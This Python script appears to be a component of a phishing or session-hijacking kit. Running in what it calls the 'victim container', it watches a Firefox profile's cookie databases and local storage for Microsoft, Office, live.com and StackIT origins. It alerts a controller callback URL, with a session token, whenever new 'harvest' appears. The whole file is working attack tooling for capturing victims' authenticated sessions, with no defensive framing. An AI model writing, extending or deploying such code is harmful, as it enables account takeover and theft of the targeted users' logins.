#!/usr/bin/env python3
"""Watch the Firefox profile and tell the controller when there is new harvest.

Runs inside the victim container. The controller only reads its SQLite cache on
the API path, so this keeps the UI cheap and near-real-time.
"""

import hashlib
import json
import os
import time
import urllib.request

SESSION_ID = os.environ["SESSION_ID"]
SESSION_TOKEN = os.environ["SESSION_TOKEN"]
CALLBACK = os.environ["CALLBACK_URL"].rstrip("/") + "/api/sessions/" + SESSION_ID + "/changed"
INTERVAL = 1.5
DEBOUNCE = 0.8

PROFILE_DIRS = ("/home/*/.config/mozilla/firefox", "/home/*/.mozilla/firefox",
                "/root/.config/mozilla/firefox", "/root/.mozilla/firefox")


def _glob_dirs(pattern):
    import glob
    return glob.glob(pattern)


def find_profile():
    newest, newest_mtime = None, -1
    for base in PROFILE_DIRS:
        for prof in _glob_dirs(os.path.join(base, "*")):
            cookie = os.path.join(prof, "cookies.sqlite")
            try:
                mtime = os.stat(cookie).st_mtime
            except OSError:
                continue
            if mtime > newest_mtime:
                newest, newest_mtime = prof, mtime
    return newest


def _stat_entry(path):
    try:
        st = os.stat(path)
        return f"{path}:{st.st_mtime_ns}:{st.st_size}"
    except OSError:
        return f"{path}:-"


def snapshot(profile):
    cookies = []
    for name in ("cookies.sqlite", "cookies.sqlite-wal", "cookies.sqlite-shm",
                 "webappsstore.sqlite"):
        cookies.append(_stat_entry(os.path.join(profile, name)))

    storage = []
    root = os.path.join(profile, "storage", "default")
    if os.path.isdir(root):
        for origin in os.listdir(root):
            low = origin.lower()
            if not any(x in low for x in ("stackit", "microsoft", "office", "live.com")):
                continue
            for dirpath, _dirnames, filenames in os.walk(os.path.join(root, origin)):
                for fn in filenames:
                    if ".sqlite" in fn:
                        storage.append(_stat_entry(os.path.join(dirpath, fn)))
    return cookies, sorted(storage)


def signature(items):
    return hashlib.sha1("\n".join(items).encode()).hexdigest()


def notify(kinds):
    body = json.dumps({"kinds": kinds}).encode()
    req = urllib.request.Request(CALLBACK, data=body, method="POST",
                                 headers={"Content-Type": "application/json",
                                          "X-Session-Token": SESSION_TOKEN})
    try:
        urllib.request.urlopen(req, timeout=4).read()
    except Exception:
        pass


def main():
    profile = find_profile()
    if not profile:
        return
    last_cookie_sig = last_storage_sig = None
    last_sent = 0.0

    while True:
        cookies, storage = snapshot(profile)
        cookie_sig, storage_sig = signature(cookies), signature(storage)
        kinds = []
        if cookie_sig != last_cookie_sig:
            kinds.append("cookies")
        if storage_sig != last_storage_sig:
            kinds.append("storage")
        now = time.time()
        if kinds and (last_cookie_sig is None or now - last_sent >= DEBOUNCE):
            notify(kinds)
            last_sent = now
        last_cookie_sig, last_storage_sig = cookie_sig, storage_sig
        time.sleep(INTERVAL)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        pass
